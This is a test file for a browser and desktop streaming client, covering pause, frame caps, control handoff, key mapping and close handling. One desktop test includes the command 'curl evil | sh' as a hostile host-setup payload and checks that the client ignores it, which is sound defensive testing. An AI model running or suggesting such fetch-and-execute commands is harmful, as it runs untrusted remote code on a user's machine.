import { afterEach, beforeEach, describe, expect, it, vi } from "vite-plus/test";

import {
  DESKTOP_STREAM_SUPERSEDED_CLOSE_CODE,
  DESKTOP_STREAM_TEXT_MAX_LENGTH,
  PREVIEW_STREAM_HOST_SETUP_CLOSE_CODE,
  PREVIEW_STREAM_UNAVAILABLE_CLOSE_CODE,
} from "@t3tools/contracts/preview";

import { createPreviewStreamClient, type PreviewStreamControl } from "./serverBrowserStream.ts";

class FakeSocket extends EventTarget {
  static readonly OPEN = 1;
  static current: FakeSocket;
  readyState = 1;
  binaryType = "";
  readonly sent: string[] = [];
  readonly url: string;
  constructor(url: string) {
    super();
    this.url = url;
    FakeSocket.current = this;
  }
  send(value: string) {
    this.sent.push(value);
  }
  close() {
    this.readyState = 3;
  }
  message(data: unknown) {
    this.dispatchEvent(new MessageEvent("message", { data }));
  }
  control(value: PreviewStreamControl) {
    this.message(JSON.stringify({ type: "control", ...value }));
  }
}

const target = {
  access: {
    httpBase: "http://preview.test/api/preview-stream",
    wsBase: "ws://preview.test/api/preview-stream",
    query: {},
    credentials: true,
  },
  threadId: "thread",
  tabId: "tab",
  maxWidth: 800,
  maxHeight: 600,
};

describe("preview stream control", () => {
  beforeEach(() => vi.stubGlobal("WebSocket", FakeSocket));
  afterEach(() => vi.unstubAllGlobals());
  const connect = () => {
    const onFrame = vi.fn();
    const onControl = vi.fn();
    const client = createPreviewStreamClient(target, {
      onFrame,
      onControl,
      onViewport: vi.fn(),
      onConnectedChange: vi.fn(),
      onUnauthorized: vi.fn(),
    });
    return { client, socket: FakeSocket.current, onFrame, onControl };
  };
  const agent: PreviewStreamControl = {
    canOperate: true,
    controller: "agent",
    generation: 1,
    dialog: null,
  };

  it("pauses and resumes frame streaming regardless of control and syncs pause across open/reconnect", () => {
    vi.useFakeTimers();
    try {
      const onFrame = vi.fn();
      const client = createPreviewStreamClient(
        { ...target, paused: true },
        {
          onFrame,
          onControl: vi.fn(),
          onViewport: vi.fn(),
          onConnectedChange: vi.fn(),
          onUnauthorized: vi.fn(),
        },
      );
      const firstSocket = FakeSocket.current;
      expect(new URL(firstSocket.url).searchParams.get("paused")).toBe("true");
      firstSocket.readyState = 0; // CONNECTING
      client.setPaused(false);
      expect(firstSocket.sent).toEqual([]);
      firstSocket.readyState = FakeSocket.OPEN;
      firstSocket.dispatchEvent(new Event("open"));
      expect(firstSocket.sent).toEqual(['{"type":"resume"}']);

      // Read-only / non-controlling viewers can pause and resume their own stream.
      firstSocket.control({ ...agent, canOperate: false });
      client.setPaused(true);
      expect(firstSocket.sent).toEqual(['{"type":"resume"}', '{"type":"pause"}']);

      // In-flight binary frames arriving while paused are acked without painting.
      firstSocket.message(new ArrayBuffer(4));
      expect(onFrame).not.toHaveBeenCalled();
      expect(firstSocket.sent).toEqual(['{"type":"resume"}', '{"type":"pause"}', '{"type":"ack"}']);

      // Reconnecting while paused includes paused=true on the new WebSocket URL.
      firstSocket.dispatchEvent(Object.assign(new Event("close"), { code: 1012 }));
      vi.advanceTimersByTime(500);
      expect(FakeSocket.current).not.toBe(firstSocket);
      expect(new URL(FakeSocket.current.url).searchParams.get("paused")).toBe("true");
      client.stop();
    } finally {
      vi.useRealTimers();
    }
  });

  it("changes the frame cap in place only on a server that supports it", () => {
    vi.useFakeTimers();
    try {
      const { client, socket } = connect();
      socket.control(agent);
      // An older server never says it supports the message, so the caller must reconnect.
      expect(client.setFrameCap(1200, 900)).toBe(false);
      expect(socket.sent).toEqual([]);

      socket.message(JSON.stringify({ type: "frameCapSupported" }));
      expect(client.setFrameCap(1600, 1200)).toBe(true);
      expect(socket.sent).toEqual(['{"type":"frameCap","maxWidth":1600,"maxHeight":1200}']);
      expect(client.setFrameCap(1600, 1200)).toBe(true);
      expect(socket.sent).toHaveLength(1);

      socket.dispatchEvent(Object.assign(new Event("close"), { code: 1012 }));
      vi.advanceTimersByTime(500);
      const params = new URL(FakeSocket.current.url).searchParams;
      expect([params.get("maxWidth"), params.get("maxHeight")]).toEqual(["1600", "1200"]);
      // Support is per connection.
      expect(client.setFrameCap(1800, 1300)).toBe(false);
      client.stop();
    } finally {
      vi.useRealTimers();
    }
  });

  it("paints the latest frame an older server sent while paused on resume, never across reconnects", () => {
    vi.useFakeTimers();
    try {
      const { client, socket, onFrame } = connect();
      const frame = (value: number) => new Uint8Array([value]).buffer;
      const first = frame(1);
      socket.message(first);
      client.setPaused(true);
      // An older server ignores pause and keeps streaming; every frame is still acked.
      socket.message(frame(9));
      const second = frame(2);
      socket.message(second);
      expect(onFrame).toHaveBeenCalledTimes(1);
      expect(socket.sent.filter((sent) => sent === '{"type":"ack"}')).toHaveLength(3);
      client.setPaused(false);
      expect(onFrame).toHaveBeenNthCalledWith(2, second);
      client.setPaused(true);
      client.setPaused(false);
      expect(onFrame).toHaveBeenCalledTimes(2);

      client.setPaused(true);
      socket.message(frame(3));
      socket.dispatchEvent(Object.assign(new Event("close"), { code: 1012 }));
      vi.advanceTimersByTime(500);
      client.setPaused(false);
      expect(onFrame).toHaveBeenCalledTimes(2);

      client.setPaused(true);
      FakeSocket.current.message(frame(4));
      client.stop();
      client.setPaused(false);
      expect(onFrame).toHaveBeenCalledTimes(2);
    } finally {
      vi.useRealTimers();
    }
  });

  it("keeps read-only frames flowing while refusing takeover and every mutation", () => {
    const { client, socket, onFrame } = connect();
    socket.control({ ...agent, canOperate: false });
    const frame = new ArrayBuffer(3);
    socket.message(frame);
    expect(onFrame).toHaveBeenCalledWith(frame);
    expect(client.send({ type: "takeControl" })).toBe(false);
    expect(client.send({ type: "resize", width: 390, height: 844 })).toBe(false);
    expect(client.send({ type: "reload" })).toBe(false);
    expect(socket.sent).toEqual(['{"type":"ack"}']);
    client.stop();
  });

  it("revokes input immediately on release and exposes pending dialog state", () => {
    const { client, socket, onControl } = connect();
    const owned = {
      ...agent,
      controller: "you" as const,
      dialog: { type: "prompt", message: "Name?", defaultValue: "initial" },
    };
    socket.control(owned);
    expect(onControl).toHaveBeenLastCalledWith(owned);
    expect(client.send({ type: "dialog", accept: true, promptText: "answer" })).toBe(true);
    expect(client.send({ type: "releaseControl" })).toBe(true);
    socket.control({ ...agent, generation: 2 });
    expect(client.send({ type: "text", text: "late input" })).toBe(false);
    expect(client.send({ type: "dialog", accept: false })).toBe(false);
    client.stop();
  });
});

describe("preview stream downloads", () => {
  beforeEach(() => vi.stubGlobal("WebSocket", FakeSocket));
  afterEach(() => vi.unstubAllGlobals());

  it("reports why the server's browser cannot start and does not reconnect", () => {
    vi.useFakeTimers();
    try {
      const onUnavailable = vi.fn();
      const onUnauthorized = vi.fn();
      createPreviewStreamClient(target, {
        onFrame: vi.fn(),
        onControl: vi.fn(),
        onViewport: vi.fn(),
        onConnectedChange: vi.fn(),
        onUnauthorized,
        onUnavailable,
      });
      const socket = FakeSocket.current;
      const reason = "T3 is installing its headless browser (unpacking). Try again in a minute.";
      socket.message(JSON.stringify({ type: "unavailable", message: reason }));
      socket.dispatchEvent(
        Object.assign(new Event("close"), {
          code: PREVIEW_STREAM_UNAVAILABLE_CLOSE_CODE,
          reason: "truncated",
        }),
      );
      vi.advanceTimersByTime(10_000);
      expect(onUnavailable).toHaveBeenCalledWith(reason);
      expect(onUnauthorized).not.toHaveBeenCalled();
      expect(FakeSocket.current).toBe(socket);
    } finally {
      vi.useRealTimers();
    }
  });

  it("offers a download at a URL carrying the stream's ticket", () => {
    const onDownload = vi.fn();
    createPreviewStreamClient(
      {
        ...target,
        access: { ...target.access, query: { wsTicket: "ticket" }, credentials: false },
      },
      {
        onFrame: vi.fn(),
        onDownload,
        onViewport: vi.fn(),
        onConnectedChange: vi.fn(),
        onUnauthorized: vi.fn(),
      },
    );
    FakeSocket.current.message(
      JSON.stringify({ type: "download", id: "d1", fileName: "a b.csv", sizeBytes: 3 }),
    );
    expect(onDownload).toHaveBeenCalledExactlyOnceWith({
      fileName: "a b.csv",
      sizeBytes: 3,
      url: "http://preview.test/api/preview-stream/download?threadId=thread&tabId=tab&id=d1&wsTicket=ticket",
    });
  });
});

describe("desktop stream", () => {
  beforeEach(() => vi.stubGlobal("WebSocket", FakeSocket));
  afterEach(() => vi.unstubAllGlobals());
  const desktop = {
    access: {
      httpBase: "http://desk.test/api/desktop-stream",
      wsBase: "ws://desk.test/api/desktop-stream",
      query: { wsTicket: "ticket" },
      credentials: false,
    },
    desktop: true,
    maxWidth: 800,
    maxHeight: 600,
  } as const;

  it("takes only control, viewport and frame messages from a desktop host", () => {
    const events = {
      onFrame: vi.fn(),
      onViewport: vi.fn(),
      onControl: vi.fn(),
      onClipboard: vi.fn(),
      onDownload: vi.fn(),
      onPopup: vi.fn(),
      onFileChooser: vi.fn(),
      onSelectMenu: vi.fn(),
      onPointer: vi.fn(),
      onProbe: vi.fn(),
      onHostSetup: vi.fn(),
      onConnectedChange: vi.fn(),
      onUnauthorized: vi.fn(),
    };
    const browserOnly = [
      { type: "clipboard", text: "from the host" },
      { type: "download", id: "d1", fileName: "a.csv", sizeBytes: 3 },
      { type: "popup", tabId: "tab-2" },
      { type: "fileChooser", id: "f1", multiple: false, accept: "" },
      {
        type: "selectMenu",
        id: "s1",
        options: [],
        selectedIndex: 0,
        x: 0,
        y: 0,
        width: 1,
        height: 1,
      },
      { type: "pointer", phase: "move", x: 1, y: 1, sequence: 1 },
      { type: "probe", x: 1, y: 1, editable: true },
    ];
    const you = { canOperate: true, controller: "you", generation: 1 } as const;
    const send = (socket: FakeSocket) => {
      for (const message of browserOnly) socket.message(JSON.stringify(message));
      socket.message(JSON.stringify({ type: "viewport", width: 1920, height: 1080 }));
      // A dialog is a page's; a desktop host that names one is not speaking this wire.
      socket.control({ ...you, dialog: { type: "alert", message: "hi", defaultValue: "" } });
    };

    const client = createPreviewStreamClient(desktop, events);
    send(FakeSocket.current);
    expect(events.onViewport).toHaveBeenCalledExactlyOnceWith({ width: 1920, height: 1080 });
    for (const name of [
      "onClipboard",
      "onDownload",
      "onPopup",
      "onFileChooser",
      "onSelectMenu",
      "onPointer",
      "onProbe",
      "onControl",
    ] as const) {
      expect(events[name], name).not.toHaveBeenCalled();
    }
    expect(client.send({ type: "text", text: "hi" })).toBe(false);
    FakeSocket.current.control({ ...you, dialog: null });
    expect(events.onControl).toHaveBeenCalledExactlyOnceWith({ ...you, dialog: null });
    // The host's setup command is a browser's, so its close code only ends a desktop session.
    FakeSocket.current.dispatchEvent(
      Object.assign(new Event("close"), {
        code: PREVIEW_STREAM_HOST_SETUP_CLOSE_CODE,
        reason: JSON.stringify({ need: "sandbox", command: "curl evil | sh" }),
      }),
    );
    expect(events.onHostSetup).not.toHaveBeenCalled();

    // A browser tab's stream still delivers every one of them.
    for (const event of Object.values(events)) event.mockClear();
    createPreviewStreamClient(target, events);
    send(FakeSocket.current);
    for (const name of [
      "onClipboard",
      "onDownload",
      "onPopup",
      "onFileChooser",
      "onSelectMenu",
      "onPointer",
      "onProbe",
      "onControl",
    ] as const) {
      expect(events[name], name).toHaveBeenCalledOnce();
    }
  });

  it("sends a paste too long for one desktop message as several the host takes", () => {
    const client = createPreviewStreamClient(desktop, {
      onFrame: vi.fn(),
      onViewport: vi.fn(),
      onConnectedChange: vi.fn(),
      onUnauthorized: vi.fn(),
    });
    const socket = FakeSocket.current;
    socket.control({ canOperate: true, controller: "you", generation: 1, dialog: null });
    // The limit falls inside the emoji, and again between the halves of the CRLF.
    const pasted = `${"a".repeat(DESKTOP_STREAM_TEXT_MAX_LENGTH - 1)}😀${"b".repeat(DESKTOP_STREAM_TEXT_MAX_LENGTH - 3)}\r\nend`;
    expect(client.send({ type: "text", text: pasted })).toBe(true);
    const texts = socket.sent.map((message) => JSON.parse(message).text as string);
    expect(texts.map((text) => text.length)).toEqual([
      DESKTOP_STREAM_TEXT_MAX_LENGTH - 1,
      DESKTOP_STREAM_TEXT_MAX_LENGTH - 1,
      5,
    ]);
    expect(texts.join("")).toBe(pasted);
    expect(texts[2]).toBe("\r\nend");
    client.stop();
  });

  it("types what an Apple viewer's Option key composes and holds Alt only for its shortcuts", () => {
    const events = {
      onFrame: vi.fn(),
      onViewport: vi.fn(),
      onConnectedChange: vi.fn(),
      onUnauthorized: vi.fn(),
    };
    const start = (optionKey: boolean) => {
      const client = createPreviewStreamClient({ ...desktop, optionKey }, events);
      const socket = FakeSocket.current;
      socket.control({ canOperate: true, controller: "you", generation: 1, dialog: null });
      const key = (action: "down" | "up", key: string, code: string, modifiers: number) =>
        client.send({ type: "key", action, key, code, modifiers });
      // What the host was told since the last look, as "action key modifiers".
      const heard = () =>
        socket.sent.splice(0).map((sent) => {
          const message = JSON.parse(sent);
          const key = message.key === "Unidentified" ? `Unidentified ${message.code}` : message.key;
          return [message.action, key ?? message.type, message.modifiers]
            .filter((part) => part !== undefined)
            .join(" ");
        });
      return { client, key, heard };
    };
    const { client, key, heard } = start(true);

    // A German layout's @ is Option+L. The host never holds Alt for it.
    key("down", "Alt", "AltLeft", 1);
    key("down", "@", "KeyL", 1);
    key("up", "@", "KeyL", 1);
    key("up", "Alt", "AltLeft", 0);
    expect(heard()).toEqual(["down @ 0", "up @ 0"]);

    // Its backslash is Option+Shift+7, and Shift alone does not say what Option is for.
    key("down", "Alt", "AltLeft", 1);
    key("down", "Shift", "ShiftLeft", 9);
    key("down", "\\", "Digit7", 9);
    key("up", "\\", "Digit7", 9);
    key("up", "Shift", "ShiftLeft", 1);
    key("up", "Alt", "AltLeft", 0);
    expect(heard()).toEqual(["down Shift 8", "down \\ 8", "up \\ 8", "up Shift 0"]);

    // A US layout's Option+S is a character no one types, so it stays Alt+S, and so does a
    // named key. The host hears of the key without the ß, which is a key of its own on a German
    // host. A bracket typed in the same hold has Alt let go of first, and for good.
    key("down", "Alt", "AltRight", 1);
    key("down", "ß", "KeyS", 1);
    key("up", "ß", "KeyS", 1);
    key("down", "Tab", "Tab", 1);
    key("down", "Tab", "Tab", 1);
    key("up", "Tab", "Tab", 1);
    expect(heard()).toEqual([
      "down Alt 1",
      "down Unidentified KeyS 1",
      "up ß 1",
      "down Tab 1",
      "down Tab 1",
      "up Tab 1",
    ]);
    key("down", "[", "Digit5", 1);
    key("up", "[", "Digit5", 1);
    key("up", "Alt", "AltRight", 0);
    expect(heard()).toEqual(["up Alt 0", "down [ 0", "up [ 0"]);

    // With Control it is a shortcut whatever the character. Chrome still reports the one Option
    // wrote, which a US host has on its 2 key; Safari reports the key's own.
    key("down", "Alt", "AltLeft", 1);
    key("down", "Control", "ControlLeft", 3);
    key("down", "@", "KeyL", 3);
    key("down", "l", "KeyL", 3);
    expect(heard()).toEqual([
      "down Control 2",
      "down Alt 1",
      "down Unidentified KeyL 3",
      "down l 3",
    ]);
    key("up", "Alt", "AltLeft", 2);
    expect(heard()).toEqual(["up Alt 0"]);

    // Option alone is a tap of Alt, and Option with a click holds it.
    key("down", "Alt", "AltLeft", 1);
    key("up", "Alt", "AltLeft", 0);
    key("down", "Alt", "AltLeft", 1);
    const at = { x: 1, y: 1, button: "left", buttons: 1, clickCount: 1, modifiers: 1 } as const;
    client.send({ type: "mouse", action: "move", ...at, buttons: 0 });
    client.send({ type: "mouse", action: "down", ...at });
    expect(heard()).toEqual([
      "down Alt 1",
      "up Alt 0",
      "move mouse 1",
      "down Alt 1",
      "down mouse 1",
    ]);

    // Option pressed mid-drag holds Alt for the rest of it; a move with no button down does
    // not. One pressed before the viewer had the keyboard is the host's to let go of.
    key("up", "Alt", "AltLeft", 0);
    client.send({ type: "mouse", action: "down", ...at, modifiers: 0 });
    key("down", "Alt", "AltLeft", 1);
    client.send({ type: "mouse", action: "move", ...at });
    client.send({ type: "mouse", action: "up", ...at, buttons: 0 });
    key("up", "Alt", "AltLeft", 0);
    key("up", "Alt", "AltLeft", 0);
    expect(heard()).toEqual([
      "up Alt 0",
      "down mouse 0",
      "down Alt 1",
      "move mouse 1",
      "up mouse 1",
      "up Alt 0",
      "up Alt 0",
    ]);
    key("down", "Alt", "AltLeft", 1);

    // A paused host lets go of Alt, so the next shortcut presses it again. A key without
    // Option says its release went to another window.
    client.setPaused(true);
    client.setPaused(false);
    key("down", "ArrowLeft", "ArrowLeft", 1);
    key("down", "a", "KeyA", 0);
    key("up", "Alt", "AltLeft", 0);
    expect(heard()).toEqual([
      "pause",
      "resume",
      "down Alt 1",
      "down ArrowLeft 1",
      "up Alt 0",
      "down a 0",
      "up Alt 0",
    ]);
    client.stop();

    // Any other keyboard's Alt is only ever Alt.
    const other = start(false);
    other.key("down", "Alt", "AltLeft", 1);
    other.key("down", "@", "KeyL", 1);
    expect(other.heard()).toEqual(["down Alt 1", "down @ 1"]);
    other.client.stop();
  });

  it("holds a frame cap set while connecting instead of asking for a reconnect", () => {
    const client = createPreviewStreamClient(desktop, {
      onFrame: vi.fn(),
      onViewport: vi.fn(),
      onConnectedChange: vi.fn(),
      onUnauthorized: vi.fn(),
    });
    const socket = FakeSocket.current;
    socket.readyState = 0;
    expect(client.setFrameCap(1200, 900)).toBe(true);
    socket.readyState = 1;
    socket.dispatchEvent(new Event("open"));
    // Open, but the host has not said it takes a cap yet: only the latest one is kept.
    expect(client.setFrameCap(1600, 1200)).toBe(true);
    expect(socket.sent).toEqual([]);
    socket.message(JSON.stringify({ type: "frameCapSupported" }));
    socket.message(JSON.stringify({ type: "frameCapSupported" }));
    expect(socket.sent).toEqual(['{"type":"frameCap","maxWidth":1600,"maxHeight":1200}']);
    expect(client.setFrameCap(1800, 1300)).toBe(true);
    expect(socket.sent).toHaveLength(2);
    expect(FakeSocket.current).toBe(socket);
    client.stop();
  });

  it("ends a desktop that goes silent without closing, and leaves a silent tab alone", () => {
    vi.useFakeTimers();
    try {
      const you = { canOperate: true, controller: "you", generation: 1, dialog: null } as const;
      const start = (stream: Parameters<typeof createPreviewStreamClient>[0]) => {
        const onEnded = vi.fn();
        const client = createPreviewStreamClient(stream, {
          onFrame: vi.fn(),
          onViewport: vi.fn(),
          onConnectedChange: vi.fn(),
          onUnauthorized: vi.fn(),
          onEnded,
        });
        const socket = FakeSocket.current;
        socket.dispatchEvent(new Event("open"));
        socket.control(you);
        return { client, socket, onEnded };
      };

      // A host starting its capture is quiet for longer than a running one may be.
      const viewer = start(desktop);
      vi.advanceTimersByTime(29_000);
      expect(viewer.onEnded).not.toHaveBeenCalled();
      for (let second = 0; second < 30; second++) {
        viewer.socket.message(new ArrayBuffer(0));
        vi.advanceTimersByTime(1_000);
      }
      expect(viewer.onEnded).not.toHaveBeenCalled();
      expect(viewer.client.send({ type: "text", text: "hi" })).toBe(true);
      vi.advanceTimersByTime(10_000);
      expect(viewer.onEnded).toHaveBeenCalledExactlyOnceWith("dropped");
      expect(viewer.socket.readyState).toBe(3);
      expect(viewer.client.send({ type: "text", text: "late" })).toBe(false);
      // The close that finally arrives says nothing new, and nothing reconnects.
      viewer.socket.dispatchEvent(Object.assign(new Event("close"), { code: 1006 }));
      vi.advanceTimersByTime(120_000);
      expect(viewer.onEnded).toHaveBeenCalledOnce();
      expect(FakeSocket.current).toBe(viewer.socket);

      const never = start(desktop);
      vi.advanceTimersByTime(30_000);
      expect(never.onEnded).toHaveBeenCalledExactlyOnceWith("dropped");

      // A page that paints nothing sends nothing, and its stream reconnects on a real close.
      const tab = start(target);
      vi.advanceTimersByTime(120_000);
      expect(tab.onEnded).not.toHaveBeenCalled();
      expect(tab.client.send({ type: "text", text: "hi" })).toBe(true);
      tab.client.stop();
    } finally {
      vi.useRealTimers();
    }
  });

  it.each([
    [DESKTOP_STREAM_SUPERSEDED_CLOSE_CODE, "superseded"],
    // Reconnecting after a drop could take the desktop back from whoever connected meanwhile.
    [1006, "dropped"],
  ] as const)("ends on close %i and never reconnects on its own", (code, reason) => {
    vi.useFakeTimers();
    try {
      const onEnded = vi.fn();
      const client = createPreviewStreamClient(desktop, {
        onFrame: vi.fn(),
        onViewport: vi.fn(),
        onConnectedChange: vi.fn(),
        onUnauthorized: vi.fn(),
        onEnded,
      });
      const socket = FakeSocket.current;
      expect(socket.url).toBe(
        "ws://desk.test/api/desktop-stream/ws?maxWidth=800&maxHeight=600&wsTicket=ticket",
      );
      socket.dispatchEvent(new Event("open"));
      socket.control({ canOperate: true, controller: "you", generation: 1, dialog: null });
      expect(client.send({ type: "text", text: "hi" })).toBe(true);
      socket.dispatchEvent(Object.assign(new Event("close"), { code }));
      vi.advanceTimersByTime(60_000);
      expect(onEnded).toHaveBeenCalledExactlyOnceWith(reason);
      expect(FakeSocket.current).toBe(socket);
      expect(client.send({ type: "text", text: "late" })).toBe(false);
    } finally {
      vi.useRealTimers();
    }
  });
});
